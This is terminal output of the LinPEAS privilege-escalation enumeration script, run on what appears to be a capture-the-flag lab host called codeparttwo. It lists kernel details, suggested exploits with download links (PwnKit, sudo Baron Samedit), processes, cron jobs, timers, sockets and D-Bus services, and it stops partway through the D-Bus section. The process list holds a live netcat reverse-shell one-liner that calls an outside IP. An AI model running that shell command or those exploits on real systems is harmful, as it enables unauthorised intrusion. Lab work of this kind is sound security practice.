marco@codeparttwo:~$ ./linpeas.sh



                            ▄▄▄▄▄▄▄▄▄▄▄▄▄▄
                    ▄▄▄▄▄▄▄             ▄▄▄▄▄▄▄▄
             ▄▄▄▄▄▄▄      ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄  ▄▄▄▄
         ▄▄▄▄     ▄ ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄ ▄▄▄▄▄▄
         ▄    ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
         ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄ ▄▄▄▄▄       ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
         ▄▄▄▄▄▄▄▄▄▄▄          ▄▄▄▄▄▄               ▄▄▄▄▄▄ ▄
         ▄▄▄▄▄▄              ▄▄▄▄▄▄▄▄                 ▄▄▄▄
         ▄▄                  ▄▄▄ ▄▄▄▄▄                  ▄▄▄
         ▄▄                ▄▄▄▄▄▄▄▄▄▄▄▄                  ▄▄
         ▄            ▄▄ ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄   ▄▄
         ▄      ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
         ▄▄▄▄▄▄▄▄▄▄▄▄▄▄                                ▄▄▄▄
         ▄▄▄▄▄  ▄▄▄▄▄                       ▄▄▄▄▄▄     ▄▄▄▄
         ▄▄▄▄   ▄▄▄▄▄                       ▄▄▄▄▄      ▄ ▄▄
         ▄▄▄▄▄  ▄▄▄▄▄        ▄▄▄▄▄▄▄        ▄▄▄▄▄     ▄▄▄▄▄
         ▄▄▄▄▄▄  ▄▄▄▄▄▄▄      ▄▄▄▄▄▄▄      ▄▄▄▄▄▄▄   ▄▄▄▄▄
          ▄▄▄▄▄▄▄▄▄▄▄▄▄▄        ▄          ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
         ▄▄▄▄▄▄▄▄▄▄▄▄▄                       ▄▄▄▄▄▄▄▄▄▄▄▄▄▄
         ▄▄▄▄▄▄▄▄▄▄▄                         ▄▄▄▄▄▄▄▄▄▄▄▄▄▄
         ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄            ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
          ▀▀▄▄▄   ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄ ▄▄▄▄▄▄▄▀▀▀▀▀▀
               ▀▀▀▄▄▄▄▄      ▄▄▄▄▄▄▄▄▄▄  ▄▄▄▄▄▄▀▀
                     ▀▀▀▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▀▀▀

    /---------------------------------------------------------------------------------\
    |                             Do you like PEASS?                                  |
    |---------------------------------------------------------------------------------|
    |         Learn Cloud Hacking       :     https://training.hacktricks.xyz         |
    |         Follow on Twitter         :     @hacktricks_live                        |
    |         Respect on HTB            :     SirBroccoli                             |
    |---------------------------------------------------------------------------------|
    |                                 Thank you!                                      |
    \---------------------------------------------------------------------------------/
          LinPEAS-ng by carlospolop

ADVISORY: This script should be used for authorized penetration testing and/or educational purposes only. Any misuse of this software will not be the responsibility of the author or of any other collaborator. Use it at your own computers and/or with the computer owner's permission.

Linux Privesc Checklist: https://book.hacktricks.wiki/en/linux-hardening/linux-privilege-escalation-checklist.html
 LEGEND:
  RED/YELLOW: 95% a PE vector
  RED: You should take a look to it
  LightCyan: Users with console
  Blue: Users without console & mounted devs
  Green: Common things (users, groups, SUID/SGID, mounts, .sh scripts, cronjobs)
  LightMagenta: Your username

 Starting LinPEAS. Caching Writable Folders...
                               ╔═══════════════════╗
═══════════════════════════════╣ Basic information ╠═══════════════════════════════
                               ╚═══════════════════╝
OS: Linux version 5.4.0-216-generic (buildd@lcy02-amd64-014) (gcc version 9.4.0 (Ubuntu 9.4.0-1ubuntu1~20.04.2)) #236-Ubuntu SMP Fri Apr 11 19:53:21 UTC 2025
User & Groups: uid=1000(marco) gid=1000(marco) groups=1000(marco),1003(backups)
Hostname: codeparttwo

[+] /usr/bin/ping is available for network discovery (LinPEAS can discover hosts, learn more with -h)
[+] /usr/bin/bash is available for network discovery, port scanning and port forwarding (LinPEAS can discover hosts, scan ports, and forward ports. Learn more with -h)
[+] /usr/bin/nc is available for network discovery & port scanning (LinPEAS can discover hosts and scan ports, learn more with -h)


Caching directories . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . DONE

                              ╔════════════════════╗
══════════════════════════════╣ System Information ╠══════════════════════════════
                              ╚════════════════════╝
╔══════════╣ Operative system
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#kernel-exploits
Linux version 5.4.0-216-generic (buildd@lcy02-amd64-014) (gcc version 9.4.0 (Ubuntu 9.4.0-1ubuntu1~20.04.2)) #236-Ubuntu SMP Fri Apr 11 19:53:21 UTC 2025
Distributor ID: Ubuntu
Description:    Ubuntu 20.04.6 LTS
Release:        20.04
Codename:       focal

╔══════════╣ Sudo version
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#sudo-version
Sudo version 1.8.31


╔══════════╣ PATH
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#writable-path-abuses
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin

╔══════════╣ Date & uptime
Mon 15 Dec 2025 05:34:27 PM UTC
 17:34:27 up 13:33,  1 user,  load average: 0.16, 0.28, 0.26

╔══════════╣ Unmounted file-system?
╚ Check if you can mount umounted devices
/dev/disk/by-id/dm-uuid-LVM-hJbd8COUdEF4zzaHrewU2603bRtY5GvGcOCK6Cf88NXzMO13G4273WzPOeWfQAdD / ext4 defaults 0 1
/dev/disk/by-uuid/7c23020b-56c7-4c9e-b9e8-ab141596ef3d /boot ext4 defaults 0 1
proc /proc proc defaults,hidepid=2,gid=1000 0 0
/dev/mapper/ubuntu--vg-swap     none    swap    sw      0       0

╔══════════╣ Any sd*/disk* disk in /dev? (limit 20)
disk
sda
sda1
sda2
sda3
sda4

╔══════════╣ Environment
╚ Any private information inside environment variables?
LESSOPEN=| /usr/bin/lesspipe %s
USER=marco
SSH_CLIENT=10.10.16.124 43836 22
SHLVL=1
MOTD_SHOWN=pam
HOME=/home/marco
SSH_TTY=/dev/pts/0
LOGNAME=marco
_=./linpeas.sh
TERM=xterm-256color
XDG_RUNTIME_DIR=/run/user/1000
LANG=en_US.UTF-8
SHELL=/bin/bash
LESSCLOSE=/usr/bin/lesspipe %s %s
PWD=/home/marco
SSH_CONNECTION=10.10.16.124 43836 10.10.11.82 22

╔══════════╣ Searching Signature verification failed in dmesg
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#dmesg-signature-verification-failed
dmesg Not Found

╔══════════╣ Executing Linux Exploit Suggester
╚ https://github.com/mzet-/linux-exploit-suggester
[+] [CVE-2021-4034] PwnKit

   Details: https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt
   Exposure: probable
   Tags: [ ubuntu=10|11|12|13|14|15|16|17|18|19|20|21 ],debian=7|8|9|10|11,fedora,manjaro
   Download URL: https://codeload.github.com/berdav/CVE-2021-4034/zip/main

[+] [CVE-2021-3156] sudo Baron Samedit

   Details: https://www.qualys.com/2021/01/26/cve-2021-3156/baron-samedit-heap-based-overflow-sudo.txt
   Exposure: probable
   Tags: mint=19,[ ubuntu=18|20 ], debian=10
   Download URL: https://codeload.github.com/blasty/CVE-2021-3156/zip/main

[+] [CVE-2021-3156] sudo Baron Samedit 2

   Details: https://www.qualys.com/2021/01/26/cve-2021-3156/baron-samedit-heap-based-overflow-sudo.txt
   Exposure: probable
   Tags: centos=6|7|8,[ ubuntu=14|16|17|18|19|20 ], debian=9|10
   Download URL: https://codeload.github.com/worawit/CVE-2021-3156/zip/main

[+] [CVE-2021-22555] Netfilter heap out-of-bounds write

   Details: https://google.github.io/security-research/pocs/linux/cve-2021-22555/writeup.html
   Exposure: probable
   Tags: [ ubuntu=20.04 ]{kernel:5.8.0-*}
   Download URL: https://raw.githubusercontent.com/google/security-research/master/pocs/linux/cve-2021-22555/exploit.c
   ext-url: https://raw.githubusercontent.com/bcoles/kernel-exploits/master/CVE-2021-22555/exploit.c
   Comments: ip_tables kernel module must be loaded

[+] [CVE-2017-5618] setuid screen v4.5.0 LPE

   Details: https://seclists.org/oss-sec/2017/q1/184
   Exposure: less probable
   Download URL: https://www.exploit-db.com/download/https://www.exploit-db.com/exploits/41154


Vulnerable to CVE-2021-3560

╔══════════╣ Protections
═╣ AppArmor enabled? .............. You do not have enough privilege to read the profile set.
apparmor module is loaded.
═╣ AppArmor profile? .............. unconfined
═╣ is linuxONE? ................... s390x Not Found
═╣ grsecurity present? ............ grsecurity Not Found
═╣ PaX bins present? .............. PaX Not Found
═╣ Execshield enabled? ............ Execshield Not Found
═╣ SELinux enabled? ............... sestatus Not Found
═╣ Seccomp enabled? ............... disabled
═╣ User namespace? ................ enabled
═╣ Cgroup2 enabled? ............... enabled
═╣ Is ASLR enabled? ............... Yes
═╣ Printer? ....................... No
═╣ Is this a virtual machine? ..... Yes (vmware)

╔══════════╣ Kernel Modules Information
══╣ Kernel modules with weak perms?

══╣ Kernel modules loadable?
Modules can be loaded



                                   ╔═══════════╗
═══════════════════════════════════╣ Container ╠═══════════════════════════════════
                                   ╚═══════════╝
╔══════════╣ Container related tools present (if any):
/usr/sbin/apparmor_parser
/usr/bin/nsenter
/usr/bin/unshare
/usr/sbin/chroot
/usr/sbin/capsh
/usr/sbin/setcap
/usr/sbin/getcap

╔══════════╣ Container details
═╣ Is this a container? ........... No
═╣ Any running containers? ........ No



                                     ╔═══════╗
═════════════════════════════════════╣ Cloud ╠═════════════════════════════════════
                                     ╚═══════╝
Learn and practice cloud hacking techniques in https://training.hacktricks.xyz

═╣ GCP Virtual Machine? ................. No
═╣ GCP Cloud Funtion? ................... No
═╣ AWS ECS? ............................. No
═╣ AWS EC2? ............................. No
═╣ AWS EC2 Beanstalk? ................... No
═╣ AWS Lambda? .......................... No
═╣ AWS Codebuild? ....................... No
═╣ DO Droplet? .......................... No
═╣ IBM Cloud VM? ........................ No
═╣ Azure VM or Az metadata? ............. No
═╣ Azure APP or IDENTITY_ENDPOINT? ...... No
═╣ Azure Automation Account? ............ No
═╣ Aliyun ECS? .......................... No
═╣ Tencent CVM? ......................... No



                ╔════════════════════════════════════════════════╗
════════════════╣ Processes, Crons, Timers, Services and Sockets ╠════════════════
                ╚════════════════════════════════════════════════╝
╔══════════╣ Running processes (cleaned)
╚ Check weird & unexpected processes run by root: https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#processes
Looks like /etc/fstab has hidepid=2, so ps will not show processes of other users
root         681  0.0  0.0   2488   516 ?        S    04:00   0:00  _ bpfilter_umh
root           1  0.0  0.5 168236 11676 ?        Ss   04:00   0:03 /sbin/init maybe-ubiquity
root         471  0.0  9.5 302760 192040 ?       S<s  04:00   0:07 /lib/systemd/systemd-journald
root         507  0.0  0.3  22912  6260 ?        Ss   04:00   0:01 /lib/systemd/systemd-udevd
root         648  0.0  0.8 214700 18048 ?        SLsl 04:00   0:04 /sbin/multipathd -d -s
systemd+     682  0.0  0.3  90888  6132 ?        Ssl  04:00   0:05 /lib/systemd/systemd-timesyncd
  └─(Caps) 0x0000000002000000=cap_sys_time
root         686  0.0  0.0  11356  1616 ?        S<sl 04:00   0:01 /sbin/auditd
root         688  0.0  0.2  76716  4448 ?        S<sl 04:00   0:01  _ /sbin/audispd
_laurel      691  0.0  0.3  10768  6956 ?        S<   04:00   0:02      _ /usr/local/sbin/laurel --config /etc/laurel/config.toml
  └─(Caps) 0x0000000000080004=cap_dac_read_search,cap_sys_ptrace
root         723  0.0  0.5  47548 10416 ?        Ss   04:00   0:00 /usr/bin/VGAuthService
root         724  0.0  0.4 311544  8640 ?        Ssl  04:00   0:35 /usr/bin/vmtoolsd
root         728  0.0  0.3 235572  7488 ?        Ssl  04:00   0:01 /usr/lib/accountsservice/accounts-daemon
message+     729  0.0  0.2   7584  4600 ?        Ss   04:00   0:00 /usr/bin/dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only
  └─(Caps) 0x0000000020000000=cap_audit_write
root         734  0.0  0.1  81956  3784 ?        Ssl  04:00   0:01 /usr/sbin/irqbalance --foreground
root         735  0.0  0.9  29684 18572 ?        Ss   04:00   0:00 /usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers
root         736  0.0  0.3 232732  6792 ?        Ssl  04:00   0:00 /usr/lib/policykit-1/polkitd --no-debug
syslog       737  0.0  0.2 224344  5404 ?        Ssl  04:00   0:00 /usr/sbin/rsyslogd -n -iNONE
root         738  0.0  0.3  17532  7928 ?        Ss   04:00   0:00 /lib/systemd/systemd-logind
root         739  0.0  0.6 393288 12200 ?        Ssl  04:00   0:00 /usr/lib/udisks2/udisksd
root         771  0.0  0.5 315104 11236 ?        Ssl  04:00   0:00 /usr/sbin/ModemManager
systemd+     781  0.0  0.3  19080  7328 ?        Ss   04:00   0:01 /lib/systemd/systemd-networkd
  └─(Caps) 0x0000000000003c00=cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw
systemd+     854  0.0  0.6  25484 13004 ?        Ss   04:00   0:06 /lib/systemd/systemd-resolved
app          899  0.0  1.1  30672 23316 ?        Ss   04:00   0:06 /usr/bin/python3 /usr/bin/gunicorn -w 4 --error-logfile /dev/null --access-logfile /dev/null app:app -b 0.0.0.0:8000
app         3480  1.7  4.0 174496 81352 ?        S    16:41   0:54  _ /usr/bin/python3 /usr/bin/gunicorn -w 4 --error-logfile /dev/null --access-logfile /dev/null app:app -b 0.0.0.0:8000
app         4159  3.7  3.9 174592 80292 ?        Sl   17:19   0:34  _ /usr/bin/python3 /usr/bin/gunicorn -w 4 --error-logfile /dev/null --access-logfile /dev/null app:app -b 0.0.0.0:8000
app         4672  1.3  3.6 166256 74564 ?        Sl   17:33   0:00  _ /usr/bin/python3 /usr/bin/gunicorn -w 4 --error-logfile /dev/null --access-logfile /dev/null app:app -b 0.0.0.0:8000
app         4673  1.3  3.6 166252 74572 ?        Sl   17:33   0:00  _ /usr/bin/python3 /usr/bin/gunicorn -w 4 --error-logfile /dev/null --access-logfile /dev/null app:app -b 0.0.0.0:8000
root         908  0.0  0.1   6816  3056 ?        Ss   04:00   0:00 /usr/sbin/cron -f
root         912  0.0  1.0 396772 21720 ?        Ssl  04:00   0:20 /usr/bin/python3 /usr/bin/fail2ban-server -xf start
daemon[0m       913  0.0  0.1   3796  2284 ?        Ss   04:00   0:00 /usr/sbin/atd -f
marco       4328  0.0  0.3  14072  6156 ?        S    17:27   0:00  |   _ sshd: marco@pts/0
marco       4329  0.0  0.2   8404  5268 pts/0    Ss   17:27   0:00  |       _ -bash
marco       4680  0.4  0.1   3624  2732 pts/0    S+   17:34   0:00  |           _ /bin/sh ./linpeas.sh
marco       7859  0.0  0.0   3624  1104 pts/0    S+   17:34   0:00  |               _ /bin/sh ./linpeas.sh
marco       7863  0.0  0.1   9220  3616 pts/0    R+   17:34   0:00  |               |   _ ps fauxwww
marco       7862  0.0  0.0   3624  1104 pts/0    S+   17:34   0:00  |               _ /bin/sh ./linpeas.sh
marco       7630  0.0  0.2  14072  6004 ?        S    17:34   0:00      _ sshd: marco@pts/1
marco       7768  0.4  0.2   8304  5044 pts/1    Ss+  17:34   0:00          _ -bash
root         925  0.0  0.0   5828  1752 tty1     Ss+  04:00   0:00 /sbin/agetty -o -p -- u --noclear tty1 linux
root         927  0.0  0.1   6972  3444 ?        Ss   04:00   0:00 /bin/bash /root/scripts/cleanup_conf.sh
root         930  0.0  0.0   2636   732 ?        S    04:00   0:00  _ inotifywait -m -e modify -e delete -e attrib /home/marco --format %e %f
root         931  0.0  0.0   6972   264 ?        S    04:00   0:00  _ /bin/bash /root/scripts/cleanup_conf.sh
root        1608  0.0  0.4 249524  9696 ?        Ssl  06:19   0:00 /usr/lib/upower/upowerd
app         3857  0.0  0.0   6892  1020 ?        S    16:56   0:00 bash
app         4153  0.0  0.0   2608   596 ?        S    17:18   0:00 /bin/sh -c rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.200 9001 >/tmp/f
app         4156  0.0  0.0   5620   580 ?        S    17:18   0:00  _ cat /tmp/f
app         4157  0.0  0.0   2608   592 ?        S    17:18   0:00  _ /bin/sh -i
app         4158  0.0  0.1   3332  2052 ?        S    17:18   0:00  _ nc 10.10.14.200 9001
marco       4246  0.0  0.4  19080  9596 ?        Ss   17:27   0:00 /lib/systemd/systemd --user
marco       4247  0.0  0.1 169468  3544 ?        S    17:27   0:00  _ (sd-pam)

╔══════════╣ Processes with unusual configurations

╔══════════╣ Processes with credentials in memory (root req)
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#credentials-from-process-memory
gdm-password Not Found
gnome-keyring-daemon Not Found
lightdm Not Found
vsftpd Not Found
apache2 Not Found
sshd: process found (dump creds from memory as root)
mysql Not Found
postgres Not Found
redis-server Not Found
mongod Not Found
memcached Not Found
elasticsearch Not Found
jenkins Not Found
tomcat Not Found
nginx Not Found
php-fpm Not Found
supervisord Not Found
vncserver Not Found
xrdp Not Found
teamviewer Not Found

╔══════════╣ Opened Files by processes
Process 4246 (marco) - /lib/systemd/systemd --user
  └─ Has open files:
    └─ /proc/4246/mountinfo
    └─ /proc/swaps
    └─ /sys/fs/cgroup/unified/user.slice/user-1000.slice/user@1000.service
Process 4329 (marco) - -bash
  └─ Has open files:
    └─ /dev/pts/0
Process 7768 (marco) - -bash
  └─ Has open files:
    └─ /dev/pts/1

╔══════════╣ Processes with memory-mapped credential files

╔══════════╣ Processes whose PPID belongs to a different user (not root)
╚ You will know if a user can somehow spawn processes as a different user

╔══════════╣ Files opened by processes belonging to other users
╚ This is usually empty because of the lack of privileges to read other user processes information

╔══════════╣ Check for vulnerable cron jobs
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#scheduledcron-jobs
══╣ Cron jobs list
/usr/bin/crontab
incrontab Not Found
-rw-r--r-- 1 root root    1042 Feb 13  2020 /etc/crontab

/etc/cron.d:
total 24
drwxr-xr-x   2 root root 4096 Jun 16 12:57 .
drwxr-xr-x 106 root root 4096 Sep  1 13:26 ..
-rw-r--r--   1 root root  201 Feb 14  2020 e2scrub_all
-rw-r--r--   1 root root  712 Mar 27  2020 php
-rw-r--r--   1 root root  102 Feb 13  2020 .placeholder
-rw-r--r--   1 root root  190 Mar 14  2023 popularity-contest

/etc/cron.daily:
total 48
drwxr-xr-x   2 root root 4096 Aug 12 12:06 .
drwxr-xr-x 106 root root 4096 Sep  1 13:26 ..
-rwxr-xr-x   1 root root  376 Sep 16  2021 apport
-rwxr-xr-x   1 root root 1478 Apr  9  2020 apt-compat
-rwxr-xr-x   1 root root  355 Dec 29  2017 bsdmainutils
-rwxr-xr-x   1 root root 1187 Sep  5  2019 dpkg
-rwxr-xr-x   1 root root  377 Jan 21  2019 logrotate
-rwxr-xr-x   1 root root 1123 Feb 25  2020 man-db
-rw-r--r--   1 root root  102 Feb 13  2020 .placeholder
-rwxr-xr-x   1 root root 4574 Jul 18  2019 popularity-contest
-rwxr-xr-x   1 root root  214 Jan 20  2023 update-notifier-common

/etc/cron.hourly:
total 12
drwxr-xr-x   2 root root 4096 Mar 14  2023 .
drwxr-xr-x 106 root root 4096 Sep  1 13:26 ..
-rw-r--r--   1 root root  102 Feb 13  2020 .placeholder

/etc/cron.monthly:
total 12
drwxr-xr-x   2 root root 4096 Mar 14  2023 .
drwxr-xr-x 106 root root 4096 Sep  1 13:26 ..
-rw-r--r--   1 root root  102 Feb 13  2020 .placeholder

/etc/cron.weekly:
total 20
drwxr-xr-x   2 root root 4096 Jun 16 12:57 .
drwxr-xr-x 106 root root 4096 Sep  1 13:26 ..
-rwxr-xr-x   1 root root  813 Feb 25  2020 man-db
-rw-r--r--   1 root root  102 Feb 13  2020 .placeholder
-rwxr-xr-x   1 root root  403 Jan 20  2023 update-notifier-common

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )

══╣ Checking for specific cron jobs vulnerabilities
Checking cron directories...

╔══════════╣ System timers
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#timers
══╣ Active timers:
NEXT                        LEFT          LAST                        PASSED       UNIT                         ACTIVATES
Mon 2025-12-15 18:49:22 UTC 1h 14min left Mon 2025-12-15 04:08:01 UTC 13h ago      motd-news.timer              motd-news.service
Tue 2025-12-16 00:00:00 UTC 6h left       Mon 2025-12-15 04:00:26 UTC 13h ago      logrotate.timer              logrotate.service
Tue 2025-12-16 00:00:00 UTC 6h left       Mon 2025-12-15 04:00:26 UTC 13h ago      man-db.timer                 man-db.service
Tue 2025-12-16 03:56:19 UTC 10h left      Mon 2025-12-15 06:19:06 UTC 11h ago      fwupd-refresh.timer          fwupd-refresh.service
Tue 2025-12-16 04:15:52 UTC 10h left      Mon 2025-12-15 04:15:52 UTC 13h ago      systemd-tmpfiles-clean.timer systemd-tmpfiles-clean.service
Tue 2025-12-16 05:02:09 UTC 11h left      Mon 2025-12-15 12:04:01 UTC 5h 30min ago apt-daily.timer              apt-daily.service
Tue 2025-12-16 06:27:13 UTC 12h left      Mon 2025-12-15 06:48:58 UTC 10h ago      apt-daily-upgrade.timer      apt-daily-upgrade.service
Sun 2025-12-21 03:10:22 UTC 5 days left   Mon 2025-12-15 04:00:56 UTC 13h ago      e2scrub_all.timer            e2scrub_all.service
Mon 2025-12-22 00:00:00 UTC 6 days left   Mon 2025-12-15 04:00:26 UTC 13h ago      fstrim.timer                 fstrim.service
n/a                         n/a           n/a                         n/a          phpsessionclean.timer
n/a                         n/a           n/a                         n/a          ua-timer.timer               ua-timer.service
══╣ Disabled timers:
══╣ Additional timer files:
Potential privilege escalation in timer file: /etc/systemd/system/phpsessionclean.timer
  └─ WRITABLE_FILE: Timer target file is writable: /dev/null

╔══════════╣ Services and Service Files
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#services

══╣ Active services:
accounts-daemon.service                                                                   loaded active running Accounts Service
app.service                                                                               loaded active running CodeTwo Server
apparmor.service                                                                          loaded active exited  Load AppArmor profiles
./linpeas.sh: 3944: local: /lib/apparmor/apparmor: bad variable name
 Not Found

══╣ Disabled services:
console-getty.service                  disabled disabled
debug-shell.service                    disabled disabled
ifupdown-wait-online.service           disabled enabled
iscsid.service                         disabled enabled
./linpeas.sh: 3944: local: /sbin/iscsid: bad variable name
 Not Found

══╣ Additional service files:
./linpeas.sh: 3944: local: /usr/sbin/netfilter-persistent: bad variable name
You can't write on systemd PATH

╔══════════╣ Systemd Information
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#systemd-path---relative-paths
═╣ Systemd version and vulnerabilities? .............. 245.4
3.24
═╣ Services running as root? .....
═╣ Running services with dangerous capabilities? ...
═╣ Services with writable paths? . fail2ban.service: Uses relative path 'ExecStart=/usr/bin/fail2ban-server' (from # ExecStart=/usr/bin/fail2ban-server -xf --logtarget=sysout start)
networkd-dispatcher.service: Uses relative path '$networkd_dispatcher_args' (from ExecStart=/usr/bin/networkd-dispatcher $networkd_dispatcher_args)
rsyslog.service: Uses relative path '-n' (from ExecStart=/usr/sbin/rsyslogd -n -iNONE)

╔══════════╣ Systemd PATH
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#systemd-path---relative-paths
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

╔══════════╣ Analyzing .socket files
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#sockets
./linpeas.sh: 4207: local: /run/dmeventd-client: bad variable name

╔══════════╣ Unix Sockets Analysis
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#sockets
/run/dbus/system_bus_socket
  └─(Read Write (Weak Permissions: 666) )
  └─(Owned by root)
/run/fail2ban/fail2ban.sock
/run/irqbalance//irqbalance734.sock
  └─(Read Execute )
  └─(Owned by root)
/run/irqbalance/irqbalance734.sock
  └─(Read Execute )
  └─(Owned by root)
/run/systemd/fsck.progress
/run/systemd/journal/dev-log
  └─(Read Write (Weak Permissions: 666) )
  └─(Owned by root)
/run/systemd/journal/io.systemd.journal
/run/systemd/journal/socket
  └─(Read Write (Weak Permissions: 666) )
  └─(Owned by root)
/run/systemd/journal/stdout
  └─(Read Write (Weak Permissions: 666) )
  └─(Owned by root)
/run/systemd/journal/syslog
  └─(Read Write (Weak Permissions: 666) )
  └─(Owned by root)
/run/systemd/notify
  └─(Read Write Execute (Weak Permissions: 777) )
  └─(Owned by root)
/run/systemd/private
  └─(Read Write Execute (Weak Permissions: 777) )
  └─(Owned by root)
/run/systemd/userdb/io.systemd.DynamicUser
  └─(Read Write (Weak Permissions: 666) )
  └─(Owned by root)
/run/udev/control
/run/user/1000/bus
  └─(Read Write (Weak Permissions: 666) )
/run/user/1000/gnupg/S.dirmngr
  └─(Read Write )
/run/user/1000/gnupg/S.gpg-agent
  └─(Read Write )
/run/user/1000/gnupg/S.gpg-agent.browser
  └─(Read Write )
/run/user/1000/gnupg/S.gpg-agent.extra
  └─(Read Write )
/run/user/1000/gnupg/S.gpg-agent.ssh
  └─(Read Write )
/run/user/1000/pk-debconf-socket
  └─(Read Write (Weak Permissions: 666) )
/run/user/1000/systemd/notify
  └─(Read Write Execute )
/run/user/1000/systemd/private
  └─(Read Write Execute )
/run/uuidd/request
  └─(Read Write (Weak Permissions: 666) )
  └─(Owned by root)
/run/vmware/guestServicePipe
  └─(Read Write (Weak Permissions: 666) )
  └─(Owned by root)
/var/run/fail2ban/fail2ban.sock
/var/run/vmware/guestServicePipe
  └─(Read Write (Weak Permissions: 666) )
  └─(Owned by root)

╔══════════╣ D-Bus Analysis
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#d-bus
NAME                            PID PROCESS         USER             CONNECTION    UNIT                        SESSION DESCRIPTION
:1.0                            682 systemd-timesyn systemd-timesync :1.0          systemd-timesyncd.service   -       -
:1.1                            728 accounts-daemon[0m root             :1.1          accounts-daemon.service     -       -
:1.12                          1608 upowerd         root             :1.12         upower.service              -       -
:1.120                        22105 busctl          marco            :1.120        session-c2.scope            c2      -
:1.19                          4246 systemd         marco            :1.19         user@1000.service           -       -
:1.2                            736 polkitd         root             :1.2          polkit.service              -       -
:1.3                            739 udisksd         root             :1.3          udisks2.service             -       -
:1.4                              1 systemd         root             :1.4          init.scope                  -       -
:1.5                            738 systemd-logind  root             :1.5          systemd-logind.service      -       -
:1.6                            771 ModemManager    root             :1.6          ModemManager.service        -       -
:1.7                            781 systemd-network systemd-network  :1.7          systemd-networkd.service    -       -
:1.8                            735 networkd-dispat root             :1.8          networkd-dispatcher.service -       -
:1.9                            854 systemd-resolve systemd-resolve  :1.9          systemd-resolved.service    -       -
com.ubuntu.LanguageSelector       - -               -                (activatable) -                           -       -
com.ubuntu.SoftwareProperties     - -               -                (activatable) -                           -       -
org.freedesktop.Accounts        728 accounts-daemon[0m root             :1.1          accounts-daemon.service     -       -
org.freedesktop.DBus              1 systemd         root             -             init.scope                  -       -
org.freedesktop.ModemManager1   771 ModemManager    root             :1.6          ModemManager.service        -       -
org.freedesktop.PackageKit        - -               -                (activatable) -                           -       -
org.freedesktop.PolicyKit1      736 polkitd         root             :1.2          polkit.service              -       -
org.freedesktop.UDisks2         739 udisksd         root             :1.3          udisks2.service             -       -
org.freedesktop.UPower         1608 upowerd         root             :1.12         upower.service              -       -
org.freedesktop.bolt              - -               -                (activatable) -                           -       -
org.freedesktop.fwupd             - -               -                (activatable) -                           -       -
org.freedesktop.hostname1         - -               -                (activatable) -                           -       -
org.freedesktop.locale1           - -               -                (activatable) -                           -       -
org.freedesktop.login1          738 systemd-logind  root             :1.5          systemd-logind.service      -       -
org.freedesktop.network1        781 systemd-network systemd-network  :1.7          systemd-networkd.service    -       -
org.freedesktop.resolve1        854 systemd-resolve systemd-resolve  :1.9          systemd-resolved.service    -       -
org.freedesktop.systemd1          1 systemd         root             :1.4          init.scope                  -       -
org.freedesktop.thermald          - -               -                (activatable) -                           -       -
org.freedesktop.timedate1         - -               -                (activatable) -                           -       -
org.freedesktop.timesync1       682 systemd-timesyn systemd-timesync :1.0          systemd-timesyncd.service   -       -

╔══════════╣ D-Bus Configuration Files
Analyzing /etc/dbus-1/system.d/com.ubuntu.LanguageSelector.conf:
  └─(Allow rules in default context)
             └─                 <allow send_interface="com.ubuntu.LanguageSelector"/>
                        <allow receive_interface="com.ubuntu.LanguageSelector"
                        <allow send_destination="com.ubuntu.LanguageSelector"
Analyzing /etc/dbus-1/system.d/com.ubuntu.SoftwareProperties.conf:
  └─(Allow rules in default context)
             └─     <allow send_destination="com.ubuntu.SoftwareProperties"
